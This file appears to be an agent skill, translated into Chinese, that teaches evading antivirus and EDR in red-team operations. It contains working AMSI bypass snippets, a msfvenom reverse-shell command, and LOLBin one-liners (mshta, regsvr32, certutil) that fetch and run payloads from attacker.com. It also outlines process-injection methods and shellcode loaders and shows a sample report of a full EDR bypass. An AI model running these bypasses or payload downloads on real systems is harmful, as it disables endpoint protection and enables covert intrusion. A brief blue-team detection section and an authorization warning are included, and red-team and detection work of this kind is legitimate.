---
name: av-edr-evasion-techniques
title: AV/EDR 规避技术
description: 在红队行动中使用 Payload 混淆、进程注入、AMSI 绕过、ETW 补丁与自定义加载器来绕过杀毒软件与端点检测与响应（EDR）解决方案。当 AV/EDR 正在拦截你的 Payload、工具或后渗透活动时使用本技能。涵盖 shellcode 加密、基于系统调用的注入、去钩子技术，以及用于 OPSEC 安全红队行动的离地攻击方法。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [av-evasion, edr-bypass, amsi-bypass, shellcode-obfuscation, process-injection, red-team, evasion, opsec]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/av-edr-evasion-techniques/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AV/EDR 规避技术

## 使用场景
- 当 AV/EDR 在红队行动中拦截你的 Payload 时
- 当你需要在启用主动安全监控的端点上执行工具时
- 在测试组织的端点检测能力时
- 在为 C2 植入体开发自定义加载器时

**⚠️ 警告**：仅在获得授权的交战中使用。未经授权的 EDR 规避是违法的。


## 前置条件
- 针对具备防御能力的目标环境（存在 EDR/AV）的进行中交战
- 理解目标的安全栈（Defender、CrowdStrike、Carbon Black 等）
- Payload 开发框架（msfvenom、Cobalt Strike、自定义工具）
- 与目标操作系统/EDR 匹配的测试环境，用于交战前验证

## 工作流程

### 阶段 1：目标 EDR 识别

```powershell
# 识别已安装的安全产品
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select displayName
wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName

# 基于进程的检测
tasklist | findstr -i "MsMpEng CrowdStrike CSFalcon SentinelOne cylance cbdefense xagt"

# 现代 EDR 枚举：
# CrowdStrike Falcon → CSFalconService, CSFalconContainer
# SentinelOne → SentinelAgent, SentinelStaticEngine
# Microsoft Defender for Endpoint → MsSense
# Carbon Black → CbDefense, RepMgr
# Cortex XDR → CryptSvc associated with Palo Alto
# Elastic EDR → elastic-agent, elastic-endpoint

# 检查 Windows Defender 是否启用
Get-MpComputerStatus | Select AntivirusEnabled, RealTimeProtectionEnabled
```

### 阶段 2：AMSI 绕过（PowerShell 上下文）

```powershell
# AMSI（反恶意软件扫描接口）会扫描 PowerShell、VBA、JScript 等。

# 方法 1：内存补丁（patch AmsiScanBuffer）
$a=[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')
$b=$a.GetField('am'+'siInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# 方法 2：上下文破坏
$mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(9076)
[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiContext","NonPublic,Static").SetValue($null,[IntPtr]$mem)

# 方法 3：绕过代码的字符串混淆
# 在运行时进行编码与解码，以规避静态检测
$e = [System.Convert]::FromBase64String("BASE64_ENCODED_BYPASS")
$decoded = [System.Text.Encoding]::UTF8.GetString($e)
Invoke-Expression $decoded

# 方法 4：基于反射的方式（撰写本文时的现状）
# 这些方法变化频繁——交战前务必测试

# 验证 AMSI 已被绕过：
# 尝试：Invoke-Mimikatz（若已绕过则不应触发 AMSI）
```

### 阶段 3：Shellcode 加密与自定义加载器

```csharp
// 概念：用 AES 加密 shellcode，在运行时解密，并注入内存
// 这样可以避免被 AV 进行静态特征匹配

// 步骤 1：从 C2 生成原始 shellcode
// msfvenom -p windows/x64/meterpreter/reverse_https LHOST=IP LPORT=PORT -f raw > shell.bin
// 或从 Cobalt Strike 导出为原始 shellcode

// 步骤 2：使用 AES-256 加密 shellcode
// python3 encrypt_shellcode.py shell.bin > encrypted.bin

// 步骤 3：自定义 C# 加载器（概念结构）：
// - 将加密后的 shellcode 作为资源嵌入
// - 在运行时进行 AES 解密
// - 分配可执行内存（VirtualAlloc）
// - 将解密后的 shellcode 复制到内存
// - 通过 CreateThread 或回调执行

// 加载器中的关键规避技术：
// - 沙箱检测（sleep、用户交互检查）
// - API 调用去钩子（直接系统调用）
// - 使用进程注入而非自我执行
// - 签名二进制文件侧加载
```

### 阶段 4：进程注入技术

```
// 常见注入方法（从最隐蔽到最嘈杂）：

// 1. Early Bird APC 注入（非常隐蔽）
//    创建挂起进程 → 排队 APC → 恢复
//    在 EDR 钩子建立之前执行

// 2. 模块践踏 / DLL Hollowing
//    加载合法 DLL → 用 shellcode 覆写 .text 段
//    在内存中看起来像合法模块

// 3. 线程劫持
//    挂起现有线程 → 修改上下文 → 恢复
//    不创建新线程（规避 CreateRemoteThread 检测）

// 4. 进程 Hollowing
//    创建挂起进程 → 解除映射 → 映射 shellcode → 恢复
//    经典方法，但已被现代 EDR 大量检测

// 5. DLL 注入（CreateRemoteThread）
//    将恶意 DLL 加载到目标进程
//    最易被检测，仅作为最后手段使用

// 明智地选择注入目标：
// 好：svchost.exe、RuntimeBroker.exe、explorer.exe（可混入）
// 差：notepad.exe 发起网络连接（可疑）
```

### 阶段 5：ETW 补丁（禁用遥测）

```powershell
# ETW（Windows 事件跟踪）向 EDR 提供数据
# 对 ETW 打补丁可以在源头停止遥测

# 概念：对 ntdll.dll 中的 EtwEventWrite 打补丁使其立即返回
# 这可以阻止 .NET CLR 事件、进程创建事件等
# 被发送给 EDR

# 注意：实现细节有意从略
# 完整实现需要理解：
# - ntdll.dll 内存布局
# - x64 函数补丁
# - 线程安全考量

# 替代方案：使用直接系统调用完全避开 ntdll 钩子
# 工具：SyscallWhispers、HellsGate、Syswhispers2/3
```

### 阶段 6：离地攻击（LOLBins）

```powershell
# 使用合法的 Windows 二进制文件执行 Payload
# 这些方式可绕过应用白名单，且触发的告警更少

# 执行：
# mshta — 执行 HTA 文件
mshta http://attacker.com/payload.hta
mshta "javascript:a=GetObject('script:http://attacker.com/payload.sct')"

# rundll32 — 执行 DLL 函数
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";document.write();

# regsvr32 — 执行 scriptlet 文件
regsvr32 /s /n /u /i:http://attacker.com/payload.sct scrobj.dll

# certutil — 下载文件
certutil -urlcache -split -f http://attacker.com/payload.exe C:\temp\payload.exe

# msbuild — 从 XML 执行内联 C# 代码
msbuild.exe malicious.csproj

# installutil — 加载 .NET 程序集
InstallUtil.exe /logfile= /LogToConsole=false /U malicious.dll

# 参考：https://lolbas-project.github.io/
```

## 🔵 蓝队检测
- **行为检测**：关注行为（进程注入、AMSI 打补丁）而非签名
- **内存扫描**：扫描进程内存以查找已知植入体特征
- **ETW 监控**：监控 ETW 打补丁尝试
- **AMSI 日志**：对 AMSI 绕过指标发出告警
- **系统调用监控**：检测绕过 ntdll 钩子的直接系统调用
- **LOLBin 监控**：对合法二进制文件的可疑使用发出告警

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| AMSI | Windows 的反恶意软件扫描接口，用于应对基于脚本的攻击 |
| ETW | Windows 事件跟踪——EDR 依赖的遥测管道 |
| 进程注入 | 在另一个进程的内存空间中执行代码 |
| 系统调用 | 直接调用内核函数，绕过用户态钩子 |
| LOLBins | 被滥用于恶意用途的合法二进制文件 |
| Shellcode 加载器 | 在内存中解密并执行 shellcode 的自定义程序 |
| 模块践踏 | 用 shellcode 覆写合法 DLL 的代码段 |

## 输出格式
```
AV/EDR 规避评估报告
==================================
目标 EDR：CrowdStrike Falcon（v6.x）
是否实现规避：是（完整绕过）

使用的技术：
1. AMSI 成功打补丁（PowerShell 执行不再被拦截）
2. ETW 已打补丁（遥测被禁用）
3. 自定义 AES 加密 shellcode 加载器 → Beacon 已部署
4. 通过 Early Bird APC 向 svchost.exe 进行进程注入
5. 通过模仿 Microsoft Teams 流量的 HTTPS 进行 C2 通信

检测缺口：
- AMSI 绕过未产生任何告警
- 进程注入未被检测（Early Bird 技术）
- 自定义加载器通过了静态与行为分析
- 网络流量与合法的 Teams 流量混为一体

建议：
1. 启用内核级 ETW 保护
2. 实施 AMSI 提供程序加固
3. 部署针对已知植入体特征的内存扫描
4. 监控可疑的父子进程关系
```

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- LOLBAS Project: [Living Off The Land Binaries](https://lolbas-project.github.io/)
- MITRE ATT&CK: [T1027 — Obfuscated Files](https://attack.mitre.org/techniques/T1027/)
- Elastic: [Evasion Techniques](https://elastic.github.io/security-research/)
- Red Team Notes: [AV Evasion](https://www.ired.team/offensive-security/code-injection-process-injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/av-edr-evasion-techniques/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
